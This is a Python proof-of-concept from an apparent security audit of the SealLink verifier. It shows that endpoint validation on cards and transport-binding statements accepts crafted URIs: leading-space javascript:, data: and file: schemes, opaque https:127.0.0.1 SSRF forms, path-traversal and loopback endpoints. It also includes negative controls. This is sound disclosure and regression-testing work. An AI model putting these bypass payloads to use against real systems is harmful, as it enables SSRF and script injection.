#!/usr/bin/env python3
"""PoC C1-07 (F-07, HIGH, Class I): _validate_transport_endpoint URI-Scheme,
SSRF, & Path-Traversal Bypasses on Card.transports[].address and
Statement(transport-binding).subject.endpoint.

Proves against unmodified SealLink v1.0.0-draft.24 (58ab5b5af4d1a8c1):
  Because seallink_verifier.py:345-374 checks `re.match(r"^[a-zA-Z][a-zA-Z0-9+.-]*:", s)`
  (unstripped) and only inspects `low.startswith("https://")`, `low.startswith("wss://")`,
  `low.startswith("http://")`, `low.startswith("ws://")`, `low.startswith("file://")`,
  `low.startswith("javascript:")`, `low.startswith("data:")`:
    1. Leading-space dangerous URI schemes (" javascript:void(0)",
       " data:text/plain,test", " file:/tmp/nonexistent", " http:/127.0.0.1")
       bypass BOTH scheme parsing AND blocklists and PASS full verify_wire_bytes
       on BOTH seallink-card/1 AND seallink-statement/1 (transport-binding)!
    2. Backslash / scheme-relative / opaque HTTP(S)/WS(S) SSRF forms
       ("https:\\\\127.0.0.1", "https:127.0.0.1", "wss:127.0.0.1") bypass
       _validate_safe_url and PASS verify_wire_bytes!
    3. Uppercase scheme + unencoded angle brackets ("HTTPS://example.com/a<>")
       bypasses _validate_safe_url and PASSES verify_wire_bytes!
    4. Path-traversal sftp ("sftp://example.com/../../tmp/test"), magnet SSRF
       peer hint ("magnet:?xt=urn:btih:...&x.pe=127.0.0.1:80"), and bare
       loopback SSH endpoint ("127.0.0.1:22") all PASS verify_wire_bytes!
  Negative Controls:
    - Unspaced "javascript:void(0)", "data:text/plain,test", "http://127.0.0.1",
      and "https://127.0.0.1" are cleanly refused with WIRE_STRING.
    - Putting " javascript:void(0)" or "https:127.0.0.1" in Statement.locators[]
      (strict LocatorUri validation) is cleanly refused with WIRE_MEMBER / WIRE_STRING.
"""
import hashlib
import os
import sys

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools"))

import seallink_ref as sl
import seallink_verifier as sv

NET = "main"
GEN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h(label: str) -> str:
    return hashlib.sha256(label.encode()).hexdigest()


def _make_card(transport: str, address: str) -> bytes:
    card = {
        "contact": "test@example.com",
        "display": "Test User",
        "kind": "person",
        "name": "id/testuser",
        "network": NET,
        "relays": [],
        "replaces": 0,
        "role": "tester",
        "seq": 1,
        "transports": [{"address": address, "transport": transport}],
        "type": "seallink-card/1",
    }
    return sl.jcs_encode(card)


def _make_tb_stmt(sk: bytes, cpk: str, transport: str, endpoint: str) -> bytes:
    ed_pk = sl.ed25519_pubkey(sl.deterministic_ed25519_seed("c1-07-ed"))
    sp = {
        "genesis": GEN,
        "issuer": {
            "name": "id/testuser",
            "owner_policy": {"kind": "key", "pk": cpk},
            "registration": {"txid": _h("reg-testuser"), "vout": 0},
        },
        "network": NET,
        "not_after": 1_800_000_000,
        "not_before": 1_700_000_000,
        "seq": 1,
        "statement_kind": "transport-binding",
        "subject": {
            "endpoint": endpoint,
            "key_alg": "ed25519",
            "key_hex": ed_pk,
            "transport": transport,
        },
        "type": "seallink-statement/1",
    }
    env = sl.sign_envelope(sp, [sk])
    return sl.jcs_encode(env)


def main() -> int:
    assert sv.jsonschema_available(), "jsonschema Draft 2020-12 MUST be installed"
    v = sv.Tier1Verifier(NET, GEN, enforce_schemas=True, require_jsonschema=True)

    sk = sl.deterministic_privkey("c1-07-signer")
    cpk = sl.compressed_pubkey(sk)

    bypass_cases = [
        ("leading-space javascript:", "ssh", " javascript:void(0)"),
        ("leading-space data:", "ssh", " data:text/plain,test"),
        ("leading-space file:", "ssh", " file:/tmp/nonexistent"),
        ("leading-space http:/127.0.0.1", "ssh", " http:/127.0.0.1"),
        ("backslash https:\\\\127.0.0.1", "ssh", "https:\\\\127.0.0.1"),
        ("opaque https:127.0.0.1", "ssh", "https:127.0.0.1"),
        ("opaque wss:127.0.0.1", "ssh", "wss:127.0.0.1"),
        ("uppercase HTTPS with <>", "ssh", "HTTPS://example.com/a<>"),
        ("sftp path traversal", "ssh", "sftp://example.com/../../tmp/test"),
        ("magnet SSRF peer hint", "ssh", "magnet:?xt=urn:btih:0123456789abcdef0123456789abcdef01234567&x.pe=127.0.0.1:80"),
        ("bare loopback SSH host:port", "ssh", "127.0.0.1:22"),
    ]

    passed_bypasses = []
    for label, transport, ep in bypass_cases:
        ok_c, res_c = v.verify_wire_bytes(_make_card(transport, ep))
        ok_s, res_s = v.verify_wire_bytes(_make_tb_stmt(sk, cpk, transport, ep))
        assert ok_c is True, f"Card bypass {label} unexpectedly failed: {res_c}"
        assert ok_s is True, f"Statement bypass {label} unexpectedly failed: {res_s}"
        passed_bypasses.append(label)

    # Negative Controls 1: Unspaced dangerous schemes / loopback URLs are refused WIRE_STRING
    nc_blocked = [
        "javascript:void(0)",
        "data:text/plain,test",
        "http://127.0.0.1/",
        "https://127.0.0.1/",
    ]
    for bad_ep in nc_blocked:
        ok_c, code_c = v.verify_wire_bytes(_make_card("ssh", bad_ep))
        ok_s, code_s = v.verify_wire_bytes(_make_tb_stmt(sk, cpk, "ssh", bad_ep))
        assert ok_c is False and code_c == "WIRE_STRING", f"NC card {bad_ep!r} got {(ok_c, code_c)}"
        assert ok_s is False and code_s == "WIRE_STRING", f"NC stmt {bad_ep!r} got {(ok_s, code_s)}"

    # Negative Control 2: Same leading-space / opaque forms rejected in LocatorUri (profile-section.locators)
    for bad_loc in (" javascript:void(0)", "https:127.0.0.1"):
        ps_env = sl.sign_envelope(
            {
                "body_sha256": _h("body"),
                "genesis": GEN,
                "issuer": {
                    "name": "id/testuser",
                    "owner_policy": {"kind": "key", "pk": cpk},
                    "registration": {"txid": _h("reg-testuser"), "vout": 0},
                },
                "locators": [bad_loc],
                "network": NET,
                "not_after": 1_800_000_000,
                "not_before": 1_700_000_000,
                "seq": 1,
                "statement_kind": "profile-section",
                "subject": {"section_kind": "example.org/bio"},
                "type": "seallink-statement/1",
            },
            [sk],
        )
        ok_l, code_l = v.verify_wire_bytes(sl.jcs_encode(ps_env))
        assert ok_l is False and code_l in ("WIRE_MEMBER", "WIRE_STRING"), f"NC locator {bad_loc!r} got {(ok_l, code_l)}"

    print("[PASS] poc_c1_07_transport_endpoint_xss_ssrf:")
    print(f"  Confirmed {len(passed_bypasses)}/{len(bypass_cases)} endpoint validation bypasses on BOTH Card and TransportBinding Statement")
    print(f"  Negative Control 1 (unspaced dangerous schemes / loopback): 4/4 REFUSED WIRE_STRING")
    print(f"  Negative Control 2 (strict LocatorUri):                     2/2 REFUSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
